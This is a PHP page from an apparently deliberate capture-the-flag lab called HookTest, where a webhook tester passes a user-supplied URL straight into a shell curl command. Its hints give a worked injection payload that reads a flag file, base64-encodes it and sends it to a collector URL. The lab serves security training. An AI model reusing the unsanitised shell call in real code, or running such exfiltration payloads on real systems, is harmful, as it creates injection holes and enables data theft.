<?php
require __DIR__.'/../lib.php';
$slug  = 'oob';
$store = __DIR__.'/store';
@mkdir($store, 0777, true);
$fired = false;

// --- webhook tester: fetches the URL you give it server-side, but shows nothing of
// the response. The command runs (curl), output discarded. No writable web dir you can
// read here — the way out is making the box call home. ---
if (isset($_GET['url']) && $_GET['url'] !== '') {
    $u = $_GET['url'];
    run_sh("curl -s -m 3 ".$u." 2>&1 >/dev/null");   // output discarded
    $fired = true;
}

$log = @file_get_contents($store.'/collector.log');
$log = $log ? rtrim($log) : '';

$css = ':root{--accent:#e05aa8;--accent-d:#b23a80}'
     . '.hk{display:flex;gap:9px;align-items:center;margin:14px 0}'
     . '.hk .m{padding:8px 12px;border:1px solid var(--border);border-radius:9px;color:var(--muted);font-family:ui-monospace,monospace;font-size:12px}'
     . '.coll{border:1px solid var(--line);border-radius:12px;overflow:hidden;margin-top:16px}'
     . '.coll .ch{display:flex;align-items:center;gap:8px;padding:10px 14px;background:linear-gradient(90deg,var(--tint),transparent);border-bottom:1px solid var(--border);font-size:12.5px;color:var(--soft)}'
     . '.coll .ch i{width:8px;height:8px;border-radius:50%;background:var(--accent);box-shadow:0 0 7px var(--accent)}'
     . '.coll pre{margin:0;padding:13px 15px;font-family:ui-monospace,monospace;font-size:12.4px;color:var(--soft);white-space:pre-wrap;word-break:break-all;min-height:20px}';
doc_open('HookTest', $css);
?>
<div class="lab">
  <div class="scene">
    <svg viewBox="0 0 1040 160" width="100%" height="160" preserveAspectRatio="xMidYMid slice">
      <rect width="1040" height="160" fill="#241029"/>
      <g transform="translate(150,80)">
        <rect x="-44" y="-26" width="88" height="52" rx="10" fill="#331637" stroke="#b23a80"/>
        <text x="0" y="5" text-anchor="middle" fill="#e05aa8" font-family="monospace" font-size="13">app</text>
      </g>
      <g transform="translate(890,80)">
        <rect x="-50" y="-26" width="100" height="52" rx="10" fill="#331637" stroke="#b23a80"/>
        <text x="0" y="5" text-anchor="middle" fill="#e05aa8" font-family="monospace" font-size="12">collector</text>
      </g>
      <path d="M198 80 H840" stroke="#e05aa8" stroke-width="2" stroke-dasharray="7 7"/>
      <polygon points="840,80 826,73 826,87" fill="#e05aa8"/>
      <circle cx="420" cy="80" r="6" fill="#ffd0ec"><animate attributeName="cx" values="210;830" dur="2.4s" repeatCount="indefinite"/></circle>
      <text x="520" y="52" text-anchor="middle" fill="#cf8cb6" font-family="monospace" font-size="12">GET /hook?…</text>
    </svg>
  </div>

  <div class="app">
    <div class="apphead">
      <div class="logo">⇄</div>
      <div><h1>HookTest</h1><div class="tagline">fire a test request at any webhook URL</div></div>
      <span class="state <?=is_solved($slug)?'solved':''?>"><?=is_solved($slug)?'solved ✓':'unsolved'?></span>
    </div>

    <?=objective('The fetch runs server-side with no output shown, and there&#39;s no writable web dir to read here. Make the server reach out and carry <code>/flags/oob.flag</code> to the collector below.')?>

    <div class="hk"><span class="m">method: GET</span><span class="m">timeout: 3s</span><span class="m">follow redirects: off</span></div>

    <form class="uform" method="get">
      <input type="text" name="url" placeholder="https://your-endpoint.example/hook"
             value="<?=htmlspecialchars($_GET['url'] ?? '')?>">
      <button class="btn">Send test request</button>
    </form>

    <?php if ($fired): ?><div class="result ok"><div class="muted">Status</div>Request sent.</div><?php endif; ?>

    <div class="coll">
      <div class="ch"><i></i> Collector — interactions received on this host</div>
      <pre><?=htmlspecialchars($log ?: '(nothing yet)')?></pre>
    </div>

    <?=hints_block([
      'No output, no writable web root — but the server can make outbound requests. Point it at something you control and watch what arrives.',
      'The collector on this page logs every request it receives. Make the injected command hit it, with the flag riding in the query string.',
      'Encode so it survives the URL: <code>url=x; curl http://127.0.0.1:8082/u_oob/log.php?d=$(cat /flags/oob.flag|base64)</code>, then base64-decode what shows up in the collector.',
    ])?>

    <?=submit_form($slug)?>
    <a class="back" href="/">← all labs</a>
  </div>
</div>
<?php doc_close();
